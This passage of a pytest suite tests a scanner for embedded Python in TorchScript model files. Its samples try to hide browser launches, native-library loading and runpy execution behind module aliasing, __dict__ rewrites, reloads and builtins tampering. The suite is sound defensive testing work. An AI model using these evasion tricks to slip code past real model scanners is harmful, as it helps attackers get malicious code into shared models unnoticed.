            b"match value:\n    case other:\n        pass\n",
            b"if enabled:\n    def helper():\n        wb = object()\n",
            b"if enabled:\n    [wb for wb in values]\n",
        ],
    )
    def test_scan_model_keeps_typed_safe_overwrite_after_unrelated_binding(
        self,
        binding: bytes,
    ) -> None:
        source = b"import webbrowser as wb\nactual = wb\n" + binding + b"wb.open = print\nactual.open('safe')\n"

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    def test_extract_python_code_scopes_suppressions_to_each_candidate(self, detector: JITScriptDetector) -> None:
        safe = b"import webbrowser as wb\nwb.open = print\nwb.open('safe')\n"
        dangerous = b"import webbrowser as wb\nwb.open('https://example.invalid')\n"
        dangerous_start = len(safe) + 1
        data = safe + b"\x00" + dangerous
        candidates: list[jit_script_module._SelectedEmbeddedPythonCandidate] = [
            (safe, (0, len(safe)), ((0, len(safe)),)),
            (
                dangerous,
                (dangerous_start, dangerous_start + len(dangerous)),
                ((dangerous_start, dangerous_start + len(dangerous)),),
            ),
        ]

        findings = detector._extract_and_check_python_code(
            data,
            "TorchScript",
            "payload.py",
            prioritized_snippets=candidates,
        )

        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "Web browser launch detected"
            for finding in findings
        )

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import webbrowser as wb\nmapping = wb.__dict__\nmapping = {}\n"
                b"mapping.update(open=print)\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import ctypes as c\nmapping = c.__dict__\nmapping = {}\n"
                b"mapping.update(CDLL=print)\nc.CDLL('payload.so')\n",
                "Native library loading detected",
            ),
        ],
    )
    def test_scan_model_keeps_typed_call_after_mapping_alias_reassignment(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    def test_scan_model_keeps_runpy_call_after_module_alias_reassignment(self) -> None:
        data = b"import runpy as rp\nactual = rp\nrp = object()\nrp.run_path = print\nactual.run_path('payload.py')\n"

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    def test_scan_model_preserves_safe_runpy_alias_after_other_alias_reassignment(self) -> None:
        data = b"import runpy as rp\nactual = rp\nactual.run_path = print\nrp = object()\nactual.run_path('safe')\n"

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_keeps_runpy_call_after_possible_alias_reassignment(self) -> None:
        data = (
            b"import runpy\nimport runpy as rp\nif enabled:\n    rp = object()\n"
            b"rp.run_path = print\nrunpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data, "payload.py")

    def test_scan_model_keeps_runpy_call_after_import_context_alias_reassignment(self) -> None:
        data = _padded_source(
            b"import runpy\nimport runpy as rp\nrp = object()\n", b"rp.run_path = print\nrunpy.run_path('payload.py')\n"
        )

        assert "Dynamic module execution detected" in _execution_patterns(data)

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import webbrowser\nwebbrowser.open('https://example.invalid')\nwebbrowser.open = print\n",
                "Web browser launch detected",
            ),
            (
                b"import ctypes\nctypes.CDLL('payload.so')\nctypes.CDLL = print\n",
                "Native library loading detected",
            ),
        ],
    )
    def test_scan_model_keeps_typed_call_before_safe_overwrite(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
                b"updates = {'run_path': original}\nrp.__dict__.update(updates)\nrp.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
                b"rp.__dict__.update({**{}, 'run_path': original})\nrp.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"updates = {'open': original}\nwb.__dict__.update(updates)\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
        ],
    )
    def test_scan_model_keeps_call_after_unproven_mapping_update(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    def test_scan_model_preserves_safe_runpy_member_after_trailing_static_update(self) -> None:
        data = b"import runpy as rp\nupdates = {}\nrp.__dict__.update(updates, run_path=print)\nrp.run_path('safe')\n"

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_ignores_restored_runpy_member_without_call(self) -> None:
        data = b"import runpy\noriginal = runpy.run_path\nrunpy.run_path = print\nrunpy.run_path = original\n"

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    def test_scan_model_ignores_stale_runpy_mapping_alias_reassignment(self) -> None:
        data = (
            b"import runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
            b"namespace = rp.__dict__\nnamespace = {}\nnamespace.update(run_path=original)\nrp.run_path('safe')\n"
        )

        assert "Dynamic module execution detected" not in _execution_patterns(data, "payload.py")

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import runpy\nrunpy.run_path = print\nimport sys\n"
                b"del sys.modules['runpy']\nimport runpy\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser\nwebbrowser.open = print\nimport sys\n"
                b"del sys.modules['webbrowser']\nimport webbrowser\nwebbrowser.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy, sys\nrunpy.run_path = print\n"
                b"sys.modules.pop('runpy')\nimport runpy\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser, sys\nwebbrowser.open = print\n"
                b"sys.modules.pop('webbrowser')\nimport webbrowser\n"
                b"webbrowser.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy, sys\ns = sys\nrunpy.run_path = print\n"
                b"s.modules.pop('runpy')\nimport runpy\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy, sys\nmodules = sys.modules\nrunpy.run_path = print\n"
                b"modules.pop('runpy')\nimport runpy\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy, sys\nevict = sys.modules.pop\nrunpy.run_path = print\n"
                b"evict('runpy')\nimport runpy\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy\nfrom sys import modules\nrunpy.run_path = print\n"
                b"modules.pop('runpy')\nimport runpy\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser, sys\nwebbrowser.open = print\n"
                b"sys.modules.clear()\nimport webbrowser\nwebbrowser.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy, sys\nrunpy.run_path = print\n"
                b"((s := sys), s.modules.pop(*('runpy',)))\nimport runpy\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy, importlib\nrunpy.run_path = print\n"
                b"importlib.reload(runpy)\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser, importlib\nwebbrowser.open = print\n"
                b"importlib.reload(webbrowser)\nwebbrowser.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
        ],
    )
    def test_scan_model_keeps_call_after_module_reimport_or_reload(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "source",
        [
            "import webbrowser as wb\nmapping = wb.__dict__\nmapping = {}\nmapping.update(open=print)\n",
            "import webbrowser as wb\nmapping: dict = wb.__dict__\nmapping: dict = {}\nmapping.update(open=print)\n",
            "import webbrowser as wb\n(mapping,) = (wb.__dict__,)\n(mapping,) = ({},)\nmapping.update(open=print)\n",
            "import webbrowser as wb\nmapping = wb.__dict__\n(mapping := {}) or mapping.update(open=print)\n",
        ],
    )
    def test_typed_safe_overwrite_rejects_rebound_mapping_alias(self, source: str) -> None:
        assert jit_script_module._compact_snippet_typed_print_overwrite_replay(source)[0] == set()

    def test_typed_safe_overwrite_preserves_forwarded_mapping_alias(self) -> None:
        source = (
            "import webbrowser as wb\nmapping = wb.__dict__\nalias = mapping\nmapping = {}\nalias.update(open=print)\n"
        )

        assert jit_script_module._compact_snippet_typed_print_overwrite_replay(source)[0] == {
            ("webbrowser.open", "S109")
        }

    @pytest.mark.parametrize(
        ("source", "expected_pattern"),
        [
            (
                b"import runpy as rp\nrp.__dict__.update(rp.run_path('payload.py') or {}, run_path=print)\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb\nwb.__dict__.update(wb.open('https://example.invalid') or {}, open=print)\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy as rp\nenabled and rp.__dict__.update(run_path=print)\nrp.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb\nenabled and wb.__dict__.update(open=print)\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy as rp\nenabled and rp.__dict__.__setitem__('run_path', print)\n"
                b"rp.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb\nenabled and dict.update(wb.__dict__, open=print)\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nenabled and dict.__setitem__(wb.__dict__, 'open', print)\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nenabled and wb.__dict__.__setitem__('open', print)\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nenabled and setattr(wb, 'open', print)\n"
                b"wb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy, types\nrp = runpy\n(rp := types.SimpleNamespace())\n"
                b"rp.run_path = print\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy, types\nrp = runpy\nfor _ in [1, 2]:\n    rp = types\n"
                b"rp.run_path = print\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser\nimport webbrowser as wb\nimport types as wb\n"
                b"wb.open = print\nwebbrowser.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
                b"mapping = rp.__dict__\nupdates = {'run_path': original}\n"
                b"mapping |= updates\nrp.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
                b"mapping = wb.__dict__\nupdates = {'open': original}\n"
                b"mapping |= updates\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy\nfrom importlib import reload as refresh\nrunpy.run_path = print\n"
                b"refresh(runpy)\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy\nfrom importlib import reload as refresh\nrunpy.run_path = print\n"
                b"refresh = (refresh(runpy), print)[1]\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy\nfrom importlib import reload as refresh\nrunpy.run_path = print\n"
                b"refresh, callback = print, refresh\ncallback(runpy)\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb\nfrom importlib import reload as refresh\nwb.open = print\n"
                b"refresh = (refresh(wb), print)[1]\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy\nother = runpy\nfrom importlib import reload as refresh\n"
                b"runpy.run_path = print\nrunpy = (refresh(runpy), print)[1]\n"
                b"other.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb\nother = wb\nfrom importlib import reload as refresh\n"
                b"wb.open = print\nwb = (refresh(wb), print)[1]\n"
                b"other.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy, importlib\nrefresh = importlib\nrunpy.run_path = print\n"
                b"refresh.reload(runpy)\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy, importlib\nrefresh = print\nrunpy.run_path = print\n"
                b"((refresh := importlib.reload), refresh(runpy))\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb, importlib\nrefresh = print\nwb.open = print\n"
                b"((refresh := importlib.reload), refresh(wb))\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy, importlib\nrunpy.run_path = print\n"
                b"((loader := importlib), loader.reload(*(runpy,)))\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb, importlib\nwb.open = print\n"
                b"importlib.reload(module=wb)\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import runpy, importlib\nrunpy.run_path = print\n"
                b"importlib.reload(**{'module': runpy})\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy, importlib\nrefresh = importlib.reload\nrunpy.run_path = print\n"
                b"(False and (refresh := print), refresh(runpy))\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy, importlib\nrefresh = importlib.reload\nrunpy.run_path = print\n"
                b"(lambda: (refresh := print))\nrefresh(runpy)\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import runpy, importlib\nrefresh = importlib.reload\nrunpy.run_path = print\n"
                b"[(refresh := print) for _ in []]\nrefresh(runpy)\nrunpy.run_path('payload.py')\n",
                "Dynamic module execution detected",
            ),
            (
                b"import webbrowser as wb, importlib\nrefresh = importlib.reload\nwb.open = print\n"
                b"[(refresh := print) for _ in [1] if False]\n"
                b"refresh(wb)\nwb.open('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import webbrowser as wb\nalias = wb\n"
                b"alias.open('https://example.invalid') or (alias := object())\nwb.open = print\n",
                "Web browser launch detected",
            ),
        ],
    )
    def test_scan_model_keeps_call_across_ordered_state_replay_edges(
        self,
        source: bytes,
        expected_pattern: str,
    ) -> None:
        assert expected_pattern in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("future_import", "should_detect"),
        [
            (b"from __future__ import annotations\n", True),
            (b"", False),
        ],
    )
    def test_scan_model_respects_deferred_annotation_side_effects(
        self,
        future_import: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            future_import
            + b"import webbrowser as wb\n"
            + b"marker: wb.__dict__.update(open=print)\n"
            + b"wb.open('https://example.invalid')\n"
        )

        assert ("Web browser launch detected" in _execution_patterns(source, "payload.py")) is should_detect

    def test_runpy_replay_applies_eager_annotation_side_effects(self) -> None:
        source = (
            "import runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
            "def payload(value: setattr(rp, 'run_path', original)):\n    pass\n"
            "((rp).run_path)('payload.py')\n"
        )

        suppressed = jit_script_module._compact_snippet_runpy_print_overwrite_calls(source)

        assert ("runpy.run_path", "S108") not in suppressed

    def test_runpy_replay_preserves_safe_state_for_deferred_annotation(self) -> None:
        source = (
            "from __future__ import annotations\nimport runpy as rp\noriginal = rp.run_path\nrp.run_path = print\n"
            "def payload(value: setattr(rp, 'run_path', original)):\n    pass\n"
            "((rp).run_path)('safe')\n"
        )

        suppressed = jit_script_module._compact_snippet_runpy_print_overwrite_calls(source)

        assert ("runpy.run_path", "S108") in suppressed

    @pytest.mark.parametrize(
        ("restored_value", "should_detect"),
        [
            (b"original", True),
            (b"print", False),
        ],
    )
    @pytest.mark.parametrize("target", [b"(wb.open,)", b"[wb.open]"])
    def test_scan_model_tracks_destructured_typed_member_assignment(
        self,
        target: bytes,
        restored_value: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            + target
            + b" = ("
            + restored_value
            + b",)\nwb.open('https://example.invalid')\n"
        )

        assert ("Web browser launch detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize(
        ("mapping_setup", "target"),
        [
            (b"", b"wb.__dict__['open']"),
            (b"mapping = wb.__dict__\n", b"mapping['open']"),
        ],
    )
    @pytest.mark.parametrize(
        ("restored_value", "should_detect"),
        [
            (b"original", True),
            (b"print", False),
        ],
    )
    def test_scan_model_tracks_typed_member_mapping_assignment(
        self,
        mapping_setup: bytes,
        target: bytes,
        restored_value: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            + mapping_setup
            + target
            + b" = "
            + restored_value
            + b"\nwb.open('https://example.invalid')\n"
        )

        assert ("Web browser launch detected" in _execution_patterns(source, "payload.py")) is should_detect

    @pytest.mark.parametrize("safe_print", [b"builtins.print", b"bi.print"])
    def test_scan_model_accepts_builtin_print_typed_overwrite(self, safe_print: bytes) -> None:
        source = (
            b"import builtins\nimport builtins as bi\nimport webbrowser as wb\nwb.open = "
            + safe_print
            + b"\nwb.open('safe')\n"
        )

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("initial_state", "replacement", "should_detect"),
        [
            (b"", b"print", False),
            (b"original = wb.open\nwb.open = print\n", b"original", True),
        ],
    )
    def test_prefix_typed_member_aliases_replay_eager_nested_generator_iterable_mutation(
        self,
        initial_state: bytes,
        replacement: bytes,
        should_detect: bool,
    ) -> None:
        source = (
            b"import webbrowser as wb\n"
            + initial_state
            + b"list(x for _ in [0] for __ in (setattr(wb, 'open', "
            + replacement
            + b"),))\nalias = wb.open\n"
        )

        aliases = jit_script_module._unsafe_typed_member_aliases(
            source,
            jit_script_module._typed_import_aliases(source),
        )

        assert ("alias" in aliases) is should_detect

    def test_scan_model_replays_dangerous_eager_nested_generator_iterable_mutation(self) -> None:
        prefix = (
            b"\x00\xffimport webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            b"list(x for _ in [0] for __ in (setattr(wb, 'open', original),))\n"
            b"alias = wb.open\n"
        )
        call_padding = _priority_snippet_padding(b"# gap\n")
        source = prefix + call_padding + b"alias('https://example.invalid')\n"

        assert "Web browser launch detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        "mutation",
        [
            b"builtins.print = original",
            b"bi.__dict__['print'] = original",
            b"setattr(bi, 'print', original)",
        ],
    )
    def test_scan_model_rejects_overwrite_from_mutated_builtin_print(self, mutation: bytes) -> None:
        source = (
            b"import builtins\nimport builtins as bi\nimport webbrowser as wb\n"
            b"original = wb.open\n" + mutation + b"\n"
            b"wb.open = builtins.print\n"
            b"wb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("setup", "default"),
        [
            (b"", b"original"),
            (b"original_print = builtins.print\ndel builtins.__dict__['print']\n", b"original_print"),
        ],
    )
    def test_scan_model_ignores_safe_builtin_print_setdefault(self, setup: bytes, default: bytes) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\n"
            b"original = wb.open\nwb.open = print\n"
            + setup
            + b"dict.setdefault(builtins.__dict__, 'print', "
            + default
            + b")\n"
            b"wb.open = builtins.print\nwb.open('safe')\n"
        )

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("setup", "target"),
        [
            (b"", b"builtins.__dict__"),
            (b"mapping = builtins.__dict__\n", b"mapping"),
            (b"", b"vars(builtins)"),
        ],
    )
    def test_scan_model_rejects_failed_setattr_on_builtin_mapping(self, setup: bytes, target: bytes) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\nsafe_print = print\n"
            b"original = wb.open\nbuiltins.print = original\n"
            + setup
            + b"try:\n    setattr("
            + target
            + b", 'print', safe_print)\nexcept AttributeError:\n    pass\n"
            b"wb.open = builtins.print\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("setup", "target"),
        [
            (b"", b"builtins"),
            (b"import builtins as bi\n", b"bi"),
            (b"mapping = builtins\n", b"mapping"),
        ],
    )
    def test_scan_model_ignores_failed_subscript_write_on_builtin_module(
        self,
        setup: bytes,
        target: bytes,
    ) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\noriginal = wb.open\n"
            + setup
            + target
            + b"['print'] = original\n"
            b"wb.open = print\nwb.open('safe')\n"
        )

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "target",
        [
            b"(builtins, builtins.print)",
            b"[builtins, builtins.print]",
        ],
    )
    def test_scan_model_respects_earlier_destructured_builtin_rebind(self, target: bytes) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\noriginal = wb.open\n" + target + b" = (object(), original)\n"
            b"wb.open = print\nwb.open('safe')\n"
        )

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        ("setup", "assignment"),
        [
            (b"", b"(bi, bi.print) = (builtins, original)"),
            (
                b"mapping = {}\n",
                b"(mapping, mapping['print']) = (builtins.__dict__, original)",
            ),
        ],
    )
    def test_scan_model_tracks_late_destructured_builtin_binding(
        self,
        setup: bytes,
        assignment: bytes,
    ) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\noriginal = wb.open\n" + setup + assignment + b"\n"
            b"wb.open = builtins.print\nwb.open('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source, "payload.py")

    @pytest.mark.parametrize(
        "target",
        [
            b"builtins = builtins.print",
            b"builtins = builtins.__dict__['print']",
        ],
    )
    def test_scan_model_respects_chained_builtin_rebind_order(self, target: bytes) -> None:
        source = (
            b"import builtins\nimport webbrowser as wb\noriginal = wb.open\n" + target + b" = original\n"
            b"wb.open = print\nwb.open('safe')\n"
        )

        assert "Web browser launch detected" not in _execution_patterns(source, "payload.py")

    def test_prefix_typed_member_aliases_ignore_scoped_capture(self) -> None:
        prefix = b"import webbrowser as wb\ndef unused():\n    alias = wb.open\n"
        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, typed_aliases)

        assert "alias" not in aliases

    def test_prefix_typed_member_aliases_track_mapping_restore(self) -> None:
        prefix = (
            b"import webbrowser as wb\noriginal = wb.open\nwb.open = print\n"
            b"wb.__dict__['open'] = original\nalias = wb.open\n"
        )
        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, typed_aliases)

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_ignore_unknown_replacement(self) -> None:
        prefix = b"import webbrowser as wb\nwb.open = len\nalias = wb.open\n"
        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, typed_aliases)

        assert "alias" not in aliases

    def test_prefix_builtins_aliases_ignore_scoped_tail_import(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = padding + b"def unused():\n    import builtins as bi\n"

        aliases = jit_script_module._builtins_import_alias_state(prefix)[0]

        assert "bi" not in aliases

    def test_prefix_builtins_aliases_drop_destructured_tail_rebind(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = b"import builtins as bi\n" + padding + b"(bi,) = (holder,)\n"

        aliases = jit_script_module._builtins_import_alias_state(prefix)[0]

        assert "bi" not in aliases

    def test_prefix_builtins_aliases_keep_destructured_tail_copy(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = padding + b"(bi,) = (builtins,)\n"

        aliases = jit_script_module._builtins_import_alias_state(prefix)[0]

        assert "bi" in aliases

    def test_prefix_builtins_aliases_ignore_scoped_destructured_tail_rebind(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = b"import builtins as bi\n" + padding + b"def unused():\n    (bi,) = (holder,)\n"

        aliases = jit_script_module._builtins_import_alias_state(prefix)[0]

        assert "bi" in aliases

    def test_prefix_alias_rebinding_fallback_skips_parseable_tail_lines(self, monkeypatch: pytest.MonkeyPatch) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = b"import builtins as bi\nimport webbrowser as wb\n" + padding + b"bi = holder\nwb = holder\n"
        calls = 0
        original = jit_script_module._has_late_alias_rebinding

        def track_fallback(candidate: bytes, alias: str) -> bool:
            nonlocal calls
            calls += 1
            return original(candidate, alias)

        monkeypatch.setattr(jit_script_module, "_has_late_alias_rebinding", track_fallback)

        builtins_aliases = jit_script_module._builtins_import_alias_state(prefix)[0]
        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        assert "bi" not in builtins_aliases
        assert "wb" not in typed_aliases
        assert calls == 0

    def test_prefix_alias_rebinding_fallback_handles_malformed_tail_lines(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = b"import builtins as bi\nimport webbrowser as wb\n" + padding + b"bi = holder +\nwb = holder +\n"

        builtins_aliases = jit_script_module._builtins_import_alias_state(prefix)[0]
        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        assert "bi" not in builtins_aliases
        assert "wb" not in typed_aliases

    def test_prefix_typed_aliases_discover_module_import_in_tail(self) -> None:
        _assert_late_prefix_typed_alias(b"import webbrowser as wb\nalias = wb.open\n")

    def test_prefix_typed_aliases_ignore_scoped_import_in_tail(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = padding + b"def unused():\n    import webbrowser as wb\n"

        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        assert "wb" not in typed_aliases

    def test_prefix_typed_aliases_ignore_scoped_destructured_tail_rebind(self) -> None:
        padding = b"# pad\n" * (jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 1)
        prefix = b"import webbrowser as wb\n" + padding + b"def unused():\n    (wb,) = (holder,)\n"

        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        assert typed_aliases["wb"] == "webbrowser"

    def test_scan_model_detects_typed_import_and_capture_after_import_context(self) -> None:
        import_padding = b"# pad\n" * (
            jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 8
        )
        call_padding = _priority_snippet_padding(b"# gap\n")
        source = (
            b"\x00\xff"
            + import_padding
            + b"import webbrowser as wb\nalias = wb.open\n"
            + call_padding
            + b"alias('https://example.invalid')\n"
        )

        assert "Web browser launch detected" in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("tail_binding", "expected"),
        [
            (b"(bi,) = (Holder,)\n", True),
            (b"(bi,) = (builtins,)\n", False),
        ],
    )
    def test_scan_model_tracks_destructured_builtins_alias_rebind_in_prefix_tail(
        self,
        tail_binding: bytes,
        expected: bool,
    ) -> None:
        import_padding = b"# pad\n" * (
            jit_script_module._MAX_EMBEDDED_PYTHON_IMPORT_CONTEXT_BYTES // len(b"# pad\n") + 8
        )
        call_padding = _priority_snippet_padding(b"# gap\n")
        source = (
            b"\x00\xffimport builtins as bi\nimport webbrowser as wb\n"
            b"class Holder:\n    print = wb.open\n"
            + import_padding
            + tail_binding
            + b"wb.open = bi.print\nwb.open('https://example.invalid')\n"
            + call_padding
        )

        assert ("Web browser launch detected" in _execution_patterns(source)) is expected

    def test_prefix_typed_member_aliases_ignore_unrelated_mapping_update(self) -> None:
        prefix = b"import webbrowser as wb\nother.update(open=1)\nalias = wb.open\n"
        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, typed_aliases)

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_propagate_callable_copy(self) -> None:
        prefix = b"import webbrowser as wb\noriginal = wb.open\nalias = original\n"
        typed_aliases = jit_script_module._typed_import_aliases(prefix)

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, typed_aliases)

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_track_shadowed_print_assignment(self) -> None:
        prefix = b"import webbrowser as wb\noriginal = wb.open\nprint = original\nwb.open = print\nalias = wb.open\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_keep_capture_before_owner_rebind(self) -> None:
        prefix = b"import webbrowser as wb\nalias = wb.open\nwb = Holder\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["alias"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_track_destructured_capture(self) -> None:
        prefix = b"import webbrowser as wb\n(opener, ignored) = (wb.open, 0)\n"

        aliases = jit_script_module._unsafe_typed_member_aliases(prefix, {})

        assert aliases["opener"] == frozenset({("webbrowser", "open", False)})

    def test_prefix_typed_member_aliases_ignore_capture_after_owner_rebind(self) -> None:
